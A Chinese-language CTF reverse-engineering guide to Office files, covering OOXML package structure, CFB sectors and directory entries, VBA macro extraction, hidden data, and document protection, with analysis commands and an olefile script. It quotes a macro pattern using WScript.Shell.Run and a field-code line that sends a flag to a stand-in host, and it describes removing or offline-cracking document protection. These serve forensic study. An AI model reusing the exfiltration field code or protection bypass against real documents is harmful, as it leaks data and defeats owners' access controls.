---
title: "CTF Reverse - Office 文档：OOXML、CFB 与宏分析"
categories: ["reverse"]
topics:
  - "OOXML 包结构与关系图"
  - "CFB 复合文档：扇区、FAT 与目录项"
  - "VBA 宏：dir 流与模块源码"
  - "隐藏数据、嵌入对象与文档保护"
signals:
  - "附件是 .docx/.xlsx/.pptx 或 .doc/.xls，要求找 flag 或分析宏"
  - "zip 内含 [Content_Types].xml、word/document.xml、xl/workbook.xml"
  - "文件头为 D0 CF 11 E0 A1 B1 1A E1 的 CFB 头"
  - "strings 命中 AutoOpen、Document_Open、Shell、powershell"
  - "文档体积异常大且含 word/media/ 或 word/embeddings/"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Reverse - Office 文档：OOXML、CFB 与宏分析

> **适用版本**：OOXML 按 ECMA-376 / ISO/IEC 29500（Office 2007 起），复合文档按 MS-CFB（Office 97-2003）；工具侧 oletools 0.60.x、olefile 0.46+、LibreOffice 24.x/25.x 系列、7-Zip 23.x，具体行为需实测
> **最后更新**：2026-12-10
> **覆盖**：从魔数识别容器、拆 OOXML 关系图、遍历 CFB 流、提 VBA 宏与嵌入对象，到定位隐藏数据与处理文档保护的完整链路
> **参考**：ECMA-376、MS-CFB、MS-OVBA、oletools 与 zipdetails 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：`PK\x03\x04` 开头，`unzip -l` 能列出 `[Content_Types].xml`**
`.docx/.xlsx/.pptx` 与启用宏的 `.docm/.xlsm` 都是 zip 容器（OPC 包），`file` 会报 "Microsoft Word 2007+" 或 "Zip archive"。清单里出现 `word/document.xml` 是 Word、`xl/workbook.xml` 是 Excel、`ppt/slides/slide1.xml` 是 PowerPoint，据此决定读哪套 XML。

**信号二：`D0 CF 11 E0 A1 B1 1A E1` 开头**
这是 CFB（Compound File Binary，旧称 OLE2）头的签名，位于 `xxd` 输出的前 8 字节。对应 `.doc/.xls/.ppt/.msg` 以及 `vbaProject.bin` 本身；容器内部是一套"小文件系统"，必须按 FAT 与目录项遍历，`strings` 只能当补充手段。

**信号三：`strings` 命中 `AutoOpen`、`Document_Open`、`Shell`、`powershell`**
说明存在可执行宏，或宏代码被当作明文塞进 XML。OOXML 侧对应 `vbaProject.bin` 部件，CFB 侧对应 `Macros` 或 `_VBA_PROJECT_CUR` 存储；命中后先定位宏，不要先去啃图片。

**信号四：体积异常大，且含 `word/media/`、`word/embeddings/`**
正常文字文档几百 KB 量级，几十 MB 说明塞了图片或 OLE 包。按 `unzip -l` 的未压缩体积排序，最大项即主要藏区；`embeddings/` 下每个 `oleObject*.bin` 都是一个需要二次识别的容器。

先用一条命令链把容器、可读面与宏风险一次问全：

    xxd -l 16 doc.bin                      # d0cf11e0 -> CFB；504b0304 -> ZIP/OOXML
    7z l -slt doc.bin | head -40           # 条目名、method、CRC、时间戳
    unzip -l doc.docx | sort -k1 -nr | head   # 按未压缩体积排序，暴露 media 与 embeddings
    zipdetails doc.docx | grep -Ei 'extra|comment|descriptor'  # extra 字段、归档注释、数据描述符
    oleid doc.doc; olevba --deobf doc.doc  # 宏风险分 + 反混淆后的源码

按序命中即停的分流：

1. 头是 `PK` 且清单规范 → OOXML 路线：读 rels 关系图，再按部件类型拆 XML。
2. 头是 `D0CF11E0` → CFB 路线：olefile 列流，olevba 取宏，oleobj 抠嵌入包。
3. 头是 `{\rtf1` → RTF 路线：`rtfobj` 提取 `objdata` 里的内嵌 OLE。
4. 三者都不是却仍被 `file` 判为 Office → 检查魔数是否被改或文件被截断，按扇区手工恢复。

四个信号任一命中就先按对应容器展开，再交叉核对——`unzip -l` 的条目数、`[Content_Types].xml` 的声明数、rels 里的 Target 数三者应当对得上，多出来或少掉的部件就是隐藏数据的第一嫌疑。

## 核心知识点

### 1. OOXML：OPC 包、关系图与三种标记语言

OOXML 是 ZIP 容器加 OPC（Open Packaging Conventions）约定：`[Content_Types].xml` 声明每个部件的类型（规范要求它作为包内第一个条目），`_rels/.rels` 记录包级关系，其中 `officeDocument` 指向入口部件；部件级关系在 `word/_rels/document.xml.rels`，用 rId 到 Target 的映射登记图片、页眉、嵌入对象与外部链接。**先读关系图再读正文**，否则只在 rels 里登记的部件会被整片漏掉。

三种标记语言共用同一套 XML 骨架：Word 是 WordprocessingML（`w:` 命名空间，正文在 `word/document.xml`，段落 `w:p`、文本段 `w:t`）；Excel 是 SpreadsheetML（表在 `xl/worksheets/sheet1.xml`，单元格 `<c r="A1" t="s"><v>7</v></c>` 中 `t="s"` 表示 `v` 是 `xl/sharedStrings.xml` 的下标，`t="inlineStr"` 才是内联文本）；PowerPoint 是 PresentationML（`ppt/slides/slide1.xml` 的文本在 `<a:t>`，备注在 `ppt/notesSlides/`）。

```text
[Content_Types].xml            部件类型表（zip 第一项）
_rels/.rels                    officeDocument -> word/document.xml 或 xl/workbook.xml
word/document.xml              正文：w:body / w:p / w:r / w:t
word/_rels/document.xml.rels   rId -> media/image1.png、embeddings/oleObject1.bin
xl/workbook.xml                <sheet r:id="rId1" state="hidden">
xl/worksheets/sheet1.xml       <c r="B3" t="s"><v>12</v></c>
xl/sharedStrings.xml           <si><t>单元格文本</t></si>
docProps/core.xml | app.xml    标题、作者、公司、模板等元数据
```

判据：`unzip -l` 的条目名应与 `[Content_Types].xml` 的 `PartName` 与 `Extension` 声明基本对应；出现清单里没有任何声明的裸文件（如 `flag.txt`、`.tar.gz`），基本是出题人手工塞进去的，直接读。

### 2. CFB：扇区、FAT/DIFAT、目录项与 MiniStream

CFB 头 512 字节（主版本 3，扇区 512B）或 4096B（主版本 4）：0x00 签名，0x18 次版本、0x1A 主版本，0x1C 字节序标记 `FF FE`，0x1E 扇区大小指数（9 表示 512，12 表示 4096），0x20 mini 扇区指数（6 表示 64），0x2C FAT 扇区数，0x30 目录首扇区，0x38 mini 流截断阈值（4096），0x3C 首个 MiniFAT 扇区，0x44 首个 DIFAT 扇区，0x4C 起 109 个 DIFAT 表项。扇区 n 的字节偏移是 `(n+1) * 扇区大小`；FAT 表项 `FFFFFFFE` 为链尾、`FFFFFFFF` 为未分配、`FFFFFFFD` 表示该扇区本身属于 FAT。

DIFAT 用来解决"FAT 扇区编号表超过头内 109 项"的问题：109 项之后接 DIFAT 扇区链，每个 DIFAT 扇区末 4 字节指向下一个 DIFAT 扇区。目录是平衡树结构，每个目录项固定 128 字节：0x00-0x3F 是 UTF-16LE 名字（最长 31 字符加 NUL），0x40 名字字节数，0x42 类型（1=storage、2=stream、5=root），0x44/0x48/0x4C 左/右/子节点 ID，0x74 起始扇区，0x78 流大小 u64。

小于 4096 字节的流不占普通扇区，而是切成 64 字节 mini 扇区由 MiniFAT 串联，内容整体存放于 `Root Entry` 指向的 mini stream 中；`dir`、`PROJECTwm` 这类小流必须走 MiniFAT，按普通扇区读会得到错位数据。

```text
WordDocument              FIB：wIdent=0xA5EC，nFib 决定后续字段布局
0Table / 1Table           FibRgFcLcb 指向的表流，存样式与字符串表
Workbook                  BIFF8：BOF 记录 0x0809、BOUNDSHEET 0x0085
PowerPoint Document       PowerPoint 的持久化对象流
\x05SummaryInformation    \x05 开头的属性集流（标题、作者、公司）
_VBA_PROJECT_CUR/VBA     dir、_VBA_PROJECT、Module1、ThisDocument 宏工程
Macros/VBA/...            旧版 Office 写宏的另一处存储，两处都要看
```

判据：`olefile.OleFileIO(f).listdir(streams=True, storages=True)` 输出里，`\x05` 开头的流是属性集；`Macros` 与 `_VBA_PROJECT_CUR` 同时存在，说明文档被不同版本编辑器改过，宏可能只写了其中一处。

### 3. VBA 宏：dir 流的压缩与模块源码偏移

`vbaProject.bin` 本身又是一个 CFB，内部 `VBA` 存储含 `dir`（工程中枢，按 MS-OVBA 压缩）、`_VBA_PROJECT`（工程级编译数据）与若干模块流（`Module1`、`Class1`、`ThisDocument`）。`dir` 解压后是记录序列：模块名（0x0019）、模块流名（0x001A）、`MODULEOFFSET`（0x0031，给出该模块流内源码文本的起始偏移）、模块类型（0x0021）；`PROJECT` 流是明文工程属性，其中 `DPB` 是工程口令的校验值、`GC` 与工程可见性相关、`CMG` 给出代码页。

MS-OVBA 的压缩是"4096 字节分块 + 每块 8 个 token"的 RLE：块头 u16 的 bit15 是压缩标志、中间 3 位固定 `011`（可当校验）、低 12 位是块长减 3；flag 字节管 8 个 token，token 低位为 1 表示原样拷贝，为 0 表示 copy token（按 4/12 位切分给出窗口偏移与长度）。手写解压最易错的是偏移相对当前 4096 窗口，而不是相对流起点。

```text
0x0019 MODULENAME         模块名
0x001A MODULESTREAMNAME   模块流名（后跟 0x0047 保留字与 0x0032 Unicode 名）
0x0031 MODULEOFFSET       该模块流内压缩源码的起始偏移
0x0021 MODULETYPE         procedural 或 document
0x002B MODULE_TERMINATOR  记录结束标记
```

模块流布局是先 p-code 性能缓存、再压缩源码，所以源码段为空而流非空就意味着只留了 p-code（VBA stomping），此时以 `olevba --show-pcode` 与 `pcodedmp` 的输出为准。`olevba` 会自动剥掉外层 OOXML、解 `dir`、按偏移解出各模块源码，手工剥壳只在需要改 `dir` 或修偏移时用。

### 4. 隐藏数据：从 media 到未分配扇区

藏点分四层，先看贴近正文的两层：①部件级——`word/media/` 的图片（LSB 隐写，或 flag 追加在 IEND 之后）、`word/embeddings/oleObject*.bin`（内嵌 OLE 包，可能再套一层压缩包）、`customXml/item1.xml`（任意 XML，常被当成格式噪音跳过）；②文本级——`w:comment` 批注、`w:instrText` 域代码（`INCLUDEPICTURE`、`DDEAUTO`、`HYPERLINK` 可在更新域时发起外部请求或执行命令）、`w:ins`/`w:del` 修订记录（删掉的原文仍在）、`state="hidden"` 或 `veryHidden` 隐藏表。

后两层不在正文附近：③元数据级——`docProps/core.xml`、`docProps/custom.xml` 与 CFB 的属性集流；④容器级——zip 的归档注释、单个条目的 extra field（如 0x5455 扩展时间戳）、EOCD 之后追加的字节，以及 CFB 中 FAT 标为 `FFFFFFFF` 的未分配扇区与流尾扇区的 slack。

判据：`strings -a` 全空但 `xxd` 或 `binwalk` 在文件尾发现第二段魔数 → 追加数据；`zipdetails` 显示 EOCD 之后仍有字节、或同一路径出现两份 central directory 条目 → 重复条目与尾随数据；CFB 的未分配扇区里常残留上一版文档内容，可完整雕刻出旧版本。

### 5. 提取手段：解包、美化与格式转换

最小链路是"解包 + 美化 + 检索"：`unzip` 或 `7z x` 展开，`xmllint --format` 把压成一行的 XML 摊开（`--xpath` 可直接取节点；`--noent` 会解析实体，别在不可信文档上随意用），`grep -rai` 全树搜关键字，`zipdetails` 看压缩层结构。二进制侧用 `olefile` 按流名精确读取，避免 `strings` 漏掉 UTF-16 文本与压缩流；宏用 `olevba`，嵌入对象用 `oleobj` 与 `rtfobj`。

纯文本视图能滤掉大量格式噪音：`libreoffice --headless --convert-to txt:Text` 把 docx/doc 转纯文本，`--convert-to csv` 转表格，`--convert-to html` 保留更多结构。转换后 flag 仍在，说明它在文本节点或域代码里；转换后消失，就去 `media/` 与 `embeddings/` 翻。

容器异常时分层降级：`7z l -slt` 读每个条目的 method、CRC 与时间戳，`7z x -so` 流式输出单条目；CFB 被截断时先按扇区重建 FAT 再交给 olefile；两者都失败再用 `binwalk -e` 做魔数雕刻，雕刻结果按偏移回填容器。

命中率最高的一步往往最土：在解包目录上 `grep -rai "flag{\|ctf{\|http" out/`，再对命中行上下各取一行，判断是文本节点、base64 串还是域代码。`strings` 只适合初筛，UTF-16 文本与压缩流它都读不出来，别用它下"没有"的结论。

### 6. 常见题型

- 宏载荷：`AutoOpen` 或 `Document_Open` 里拼命令（`Shell`、`CreateObject("WScript.Shell").Run`），字符串用 `Chr()`、`StrReverse` 或 Base64 混淆，`olevba --deobf` 后读明文，必要时再解一层编码。
- 图片藏 flag：`word/media/` 某张图跑 `zsteg`、`steghide` 或 LSB 脚本，或截掉 IEND 后看追加数据。
- 域代码外带：`w:instrText` 拼出 `INCLUDEPICTURE "http://host/?q=<flag>"`，读 XML 即得地址与拼接规则，无需真的更新域。
- 旧版本残留：CFB 未分配扇区、或 zip 内两份同名条目，用 FAT 枚举与 `zipdetails` 定位被覆盖的旧内容。
- 文档保护：`word/settings.xml` 的 `<w:documentProtection w:enforcement="1">`；没有 `w:hash` 与 `w:salt` 时删属性即可解锁，有 hash 则按 `w:cryptAlgorithmSid` 与 `w:cryptSpinCount` 迭代摘要，口令空间小时直接离线爆破。
- 嵌入对象链：`embeddings/` 里是另一个 Office 文件、压缩包或可执行文件，提取后按魔数递归识别。
- 隐藏表与外链：`xl/workbook.xml` 里 `state="hidden"`／`veryHidden` 的表，以及 `xl/externalLinks/` 指向的外部工作簿，flag 常躺在没被渲染的单元格里。

判据：能点明 flag 或载荷落在哪个部件或哪条流、以及它是否需要执行宏才可见，定位即算完成；只说出"在文档里"不算。

## 攻击链与解题流程

### Step 1：定容器与可读面

**目的**：区分 OOXML、CFB 与 RTF，避免在错误容器里反复试工具。

**命令**：`xxd -l 16 case.bin && file case.bin && 7z l -slt case.bin | head -30`

**失败分支**：`file` 只报 `data` 但 `xxd` 有 `504b0304` → 手工 `unzip -l`，可能是 zip 结构被改；报 RTF 而扩展名是 doc → 转 `rtfobj` 路线。

### Step 2：展开包或列出流

**目的**：拿到全部部件名或流名，找出与常规清单不符的项。

**命令**：OOXML 用 `unzip -o case.docx -d out && unzip -l case.docx`；CFB 用 `olefile` 遍历 `listdir(streams=True, storages=True)`。

**失败分支**：`unzip` 报中央目录损坏 → `zipdetails` 定位真实 EOCD 偏移并修复；`olefile` 报无法打开 → 检查扇区大小指数与文件尾是否被截断。

### Step 3：取宏与编译代码

**目的**：把宏源码、p-code 与工程属性一次拿全。

**命令**：`olevba --deobf case.docm > vba.txt && olevba --show-pcode case.docm`，OOXML 侧先 `unzip -o` 出 `word/vbaProject.bin` 再对之执行。

**失败分支**：只出现 `VBA MACRO` 头而无源码 → 转 `--show-pcode` 与 `pcodedmp`；连工程都不存在 → 补查 `xl/macrosheets/` 与 RTF 的 `objdata`。

### Step 4：扫隐藏数据与嵌入对象

**目的**：覆盖图片、属性、批注、域代码、未分配扇区这些非正文藏点。

**命令**：`oleobj case.doc -o ./extract; rtfobj -d case.rtf`；OOXML 侧 `grep -rai "flag\|http" out/` 加 `file out/word/media/*`。

**失败分支**：`grep` 无命中 → 转 `xmllint --format` 逐部件看域代码与批注；图片无异常 → 试 LSB 与尾部追加，仍空则回头查 FAT 未分配扇区。

### Step 5：处理保护并验证

**目的**：让受保护文档可读，或证明 flag 位置并非依赖宏执行。

**命令**：`grep -n documentProtection out/word/settings.xml`；无 hash 则删属性后 `xmllint --format` 复核，有 hash 走离线爆破或直接读 XML 绕过。

**失败分支**：删属性后仍只读 → 同时清 `w:hash`、`w:salt` 并检查是否还有 `w:enforcement`；文档整体不可解析 → 回到 Step 2 重建容器，不要改原始样本。

## 常见变体与绕过

- **扩展名伪装**：`.docx` 实为 CFB 或 RTF，按 `xxd` 魔数走对应路线，改名不会改变内容。
- **双份宏存储**：`Macros` 与 `_VBA_PROJECT_CUR` 各写一份，删掉一份另一份仍可执行，两处都提取并比对差异。
- **VBA stomping**：源码被清空或替换为无害片段而 p-code 完整，以 `--show-pcode` 与 `pcodedmp` 输出为准。
- **XLM 宏表**：Excel 4.0 公式藏在 `xl/macrosheets/`，VBA 扫描为空时补查 `<f>` 节点与 `=EXEC`／`=CALL`。
- **zip 层花招**：归档注释、extra field、EOCD 后追加字节、重复条目、CRC 与实际数据不符，逐项用 `zipdetails` 核对。
- **CFB 层花招**：主版本 4 的 4096 字节扇区被当 512 读导致整体错位；`\x05` 属性集流被忽略；未分配扇区残留旧版本。
- **保护绕过**：无 hash 的 `documentProtection` 直接删属性；有 hash 时离线爆破口令，或改写校验分支。
- **外部引用**：`externalLinks/` 的链接指向远程模板或 OLE 包，flag 在 URL、模板内容或响应里。

## 工具与脚本模板

段一：命令行 triage 与解包，先定"是什么"，再决定"怎么拆"。

    xxd -l 16 case.bin
    file case.bin
    unzip -l case.docx | sort -k1 -nr | head
    zipdetails case.docx | sed -n '1,60p'
    7z l -slt case.docx
    7z x -so case.docx word/media/image1.png > img.png
    olevba --deobf case.docm; oleid case.docm; rtfobj -d case.rtf

段二：olefile 骨架，按流名枚举并统计大小，大流优先怀疑图片与嵌入对象。

    import sys
    import olefile

    ole = olefile.OleFileIO(sys.argv[1])
    for entry in ole.listdir(streams=True, storages=True):
        name = "/".join(entry)
        if ole.get_type(name) != olefile.STGTY_STREAM:
            continue
        data = ole.openstream(name).read()
        print(f"{len(data):>9}  {name}")
    # FAT 中 FREESECT(0xFFFFFFFF) 的扇区是未分配空间，常残留旧版本内容

段三：格式美化与转换，用于把 XML 摊开、把文档降维成纯文本。

    xmllint --format out/word/document.xml | less
    xmllint --xpath '//*[local-name()="instrText"]' out/word/document.xml
    soffice --headless --convert-to txt:Text case.docx --outdir txt
    soffice --headless --convert-to csv case.xlsx --outdir csv
    grep -rai "flag\|base64\|http" out/

段四：把宏与嵌入对象当独立样本再跑一遍，避免在父文档里手工找偏移。

    unzip -o case.docm word/vbaProject.bin -d .
    olevba --show-pcode vbaProject.bin
    oleobj case.docm -o ./obj
    file ./obj/* ; binwalk ./obj/* 2>/dev/null | head -20

参数说明：`xmllint --xpath` 用 `local-name()` 匹配可以绕开命名空间前缀差异；`soffice` 转换前先备份，转换会写入目标目录；`grep -a` 确保把二进制文件也当文本搜，否则含嵌入对象的文档会被跳过；段四里的 `vbaProject.bin` 本身仍是 CFB，可完整复用段二的枚举逻辑。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 解析器报格式错误但文件能打开 | 扇区大小指数与实际不符，或文件头被改 | 以 `xxd` 前 512 字节的 0x1E 指数为准，按 512/4096 重算偏移 |
| `unzip` 报 extra bytes at end | EOCD 之后被追加了数据 | 用 `zipdetails` 定位 EOCD，取其后字节单独识别 |
| `olevba` 说无宏但打开提示启用宏 | 宏写在另一处存储，或 XLM 宏表 | 两处存储都列，补查 `macrosheets/` 与 RTF |
| `dir` 流直接读是乱码 | 未按 MS-OVBA RLE 解压 | 用 `olevba` 或 `decompress_stream`，不要当 UTF-8 明文读 |
| 图片看不出异常 | 藏在 LSB 或 IEND 之后 | 跑 `zsteg`、`steghide`，并检查文件尾是否有第二段魔数 |
| 去掉 `documentProtection` 仍只读 | hash 与 salt 仍在，或另有 enforcement 标记 | 同时清 `w:hash`、`w:salt`，复核所有 protection 属性 |

提交前逐条验证：`unzip -l` 的条目与 `[Content_Types].xml` 声明是否对得上；rels 里登记但未出现在清单的 Target 是否追过；`dir` 里每个模块的 `MODULEOFFSET` 是否都解出了源码；`docProps/`、`customXml/`、批注与修订记录是否搜过；`media/` 与 `embeddings/` 的每个对象是否都 `file` 过；所有 FAT 未分配扇区是否扫过。

## 进阶方向

- 手写 MS-OVBA 压缩与解压：理解 4096 窗口语义后，可处理被篡改偏移、工具拒绝解析的样本。
- 从 p-code 反编译伪源码：基于 `pcodedmp` 指令流做控制流重建，比读反汇编快得多。
- 文档版本差分：同一题给新旧两份，比较 `[Content_Types].xml` 与 rels 差异，能直接暴露被删部件与旧版本残留。
- OPC 部件图自动化：把 rels 与 Content_Types 建成图，用脚本枚举"未被正文引用却存在的部件"，这是找隐藏数据的通用方法。
- 保护机制逆向：还原 `documentProtection` 的迭代摘要实现，可验证口令而无需真正打开文档。
- 检测视角：从"双份宏存储""源码与 p-code 不一致""EOCD 后追加"构造检测规则，反向加深格式理解。

## 参考来源

- ECMA-376 Office Open XML 标准（OPC 包与 WordprocessingML／SpreadsheetML／PresentationML 语法） https://ecma-international.org/publications-and-standards/standards/ecma-376/ 访问于 2026-12-10
- Microsoft MS-CFB：Compound File Binary File Format（扇区、FAT、DIFAT、目录项权威定义） https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cfb/53989ce4-7b05-4f8d-829b-d08d6148375b 访问于 2026-12-10
- Microsoft MS-OVBA：Office VBA File Format Structure（`dir` 流、压缩算法、工程口令校验值） https://learn.microsoft.com/en-us/openspecs/office_file_formats/ms-ovba/575462ba-bf67-4190-9fac-c275523c75fc 访问于 2026-12-10
- decalage2/oletools（olevba、oleid、oleobj、rtfobj 的源码与 wiki，含 `--deobf`、`--show-pcode` 说明） https://github.com/decalage2/oletools 访问于 2026-12-10
- Perl IO-Compress 发行版中的 `zipdetails`（zip 结构逐字段打印，含 extra field 与 EOCD 偏移） https://metacpan.org/dist/IO-Compress 访问于 2026-12-10
- LibreOffice 官方帮助文档的命令行转换章节（`--headless --convert-to` 过滤器与输出目录行为，随版本变动，链接需按版本核对）
